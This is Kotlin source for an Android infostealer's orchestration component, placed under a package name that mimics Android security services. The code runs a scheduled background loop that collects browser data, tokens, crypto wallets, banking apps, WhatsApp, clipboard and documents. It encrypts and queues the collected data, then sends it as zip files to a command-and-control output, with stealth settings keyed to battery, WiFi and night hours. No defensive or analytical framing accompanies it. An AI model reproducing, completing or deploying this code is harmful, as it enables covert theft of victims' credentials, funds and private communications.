package com.android.security.services.grabber

import android.content.Context
import com.android.security.services.system.GrabberModule
import com.android.security.services.transport.C2Output
import com.android.security.services.crypto.OpsCrypto
import kotlinx.coroutines.*
import kotlinx.serialization.Serializable
import kotlinx.serialization.encodeToString
import kotlinx.serialization.json.Json

class GrabberOrchestrator(
    private val context: Context,
    private val scope: CoroutineScope
) {
    private val scheduler = GrabberScheduler(context)
    @Volatile private var job: Job? = null
    @Volatile private var activeOutput: C2Output? = null
    @Volatile private var autoMode = false

    fun setOutput(output: C2Output?) {
        activeOutput = output
    }

    fun isAutoMode(): Boolean = autoMode

    fun setAutoMode(enabled: Boolean) {
        autoMode = enabled
        if (enabled) start() else stop()
    }

    fun start() {
        if (job != null) return
        job = scope.launch {
            while (isActive) {
                if (autoMode) {
                    val target = scheduler.getNextScheduledTarget()
                    if (target != null) {
                        performGrab(target.target, target.deep)
                        scheduler.markScanned(target.target)
                    }
                }
                delay(scheduler.getAdaptiveDelayMs())
            }
        }
    }

    fun stop() {
        job?.cancel()
        job = null
    }

    suspend fun performGrab(target: String, deep: Boolean = true) {
        try {
            val result = when (target) {
                "all" -> GrabberModule.grabAll(context)
                "browser" -> GrabberModule.grabBrowser(context)
                "messenger" -> GrabberModule.grabMessenger(context)
                "tokens" -> GrabberModule.grabTokens(context)
                "wallets" -> GrabberModule.grabWallets(context)
                "files" -> GrabberModule.grabFiles(context)
                "clipboard" -> GrabberModule.grabClipboard(context)
                "banks" -> GrabberModule.grabBanks(context)
                "whatsapp" -> GrabberModule.grabWhatsApp(context)
                "chrome" -> GrabberModule.grabChrome(context)
                "docs" -> GrabberModule.grabDocs(context)
                else -> GrabberModule.grabAll(context)
            }

            if (result.file?.exists() == true && result.file!!.length() > 0) {
                val bytes = result.file!!.readBytes()
                val encrypted = OpsCrypto.encryptBytes(bytes) ?: bytes
                val b64 = java.util.Base64.getEncoder().encodeToString(encrypted)

                val queued = QueuedGrab(
                    id = java.util.UUID.randomUUID().toString().take(8),
                    target = target,
                    timestamp = System.currentTimeMillis(),
                    fileCount = result.files,
                    totalSize = result.size,
                    highValueCount = result.highValue,
                    summary = result.summary(),
                    encryptedData = b64
                )
                GrabberQueue.enqueue(context, queued)

                result.file!!.delete()
            } else {
                result.file?.delete()
            }

            if (GrabberQueue.shouldFlush()) {
                flushQueue()
            }
        } catch (_: Exception) {}
    }

    suspend fun flushQueue() {
        val out = activeOutput ?: return
        val batch = GrabberQueue.flush(context)
        if (batch.isEmpty()) return

        val totalSize = batch.sumOf { it.totalSize }
        val sizeStr = when {
            totalSize < 1024 -> "${totalSize}B"
            totalSize < 1024 * 1024 -> "${totalSize / 1024}KB"
            else -> "${totalSize / (1024 * 1024)}MB"
        }

        val summary = batch.joinToString("\n") { g ->
            "  [${g.id}] $g.target — ${g.fileCount} files (${g.highValueCount} HV) — ${formatSize(g.totalSize)}"
        }

        out.sendMsg(":package: **Auto-Grab Flush** — ${batch.size} batches, $sizeStr\n$summary")

        for (grab in batch) {
            try {
                val bytes = java.util.Base64.getDecoder().decode(grab.encryptedData)
                val decrypted = OpsCrypto.decryptBytes(bytes) ?: bytes
                out.sendFile(":inbox_tray: **Auto-Grab**: $grab.target (${grab.fileCount} files)", "${grab.target}_${grab.id}.zip", decrypted)
                delay(1000)
            } catch (_: Exception) {}
        }
    }

    fun getScheduler(): GrabberScheduler = scheduler

    fun getStatusReport(): String {
        val queueCount = GrabberQueue.getQueuedCount()
        val auto = if (autoMode) "ON" else "OFF"
        val config = scheduler.loadConfig()
        return ":robot: **Grabber Orchestrator**\n" +
                "Auto: $auto\n" +
                "Queued: $queueCount batches\n" +
                "Min interval: ${config.minIntervalMs / 1000}s\n" +
                "Max interval: ${config.maxIntervalMs / 1000}s\n" +
                "Battery min: ${config.batteryMinPercent}%\n" +
                "WiFi only: ${config.wifiOnly}\n" +
                "Charging only: ${config.chargingOnly}\n" +
                "Respect night: ${config.respectNightHours}"
    }

    private fun formatSize(bytes: Long): String = when {
        bytes < 1024 -> "$bytes B"
        bytes < 1024 * 1024 -> "${bytes / 1024} KB"
        else -> "${"%.1f".format(bytes / (1024.0 * 1024.0))} MB"
    }
}
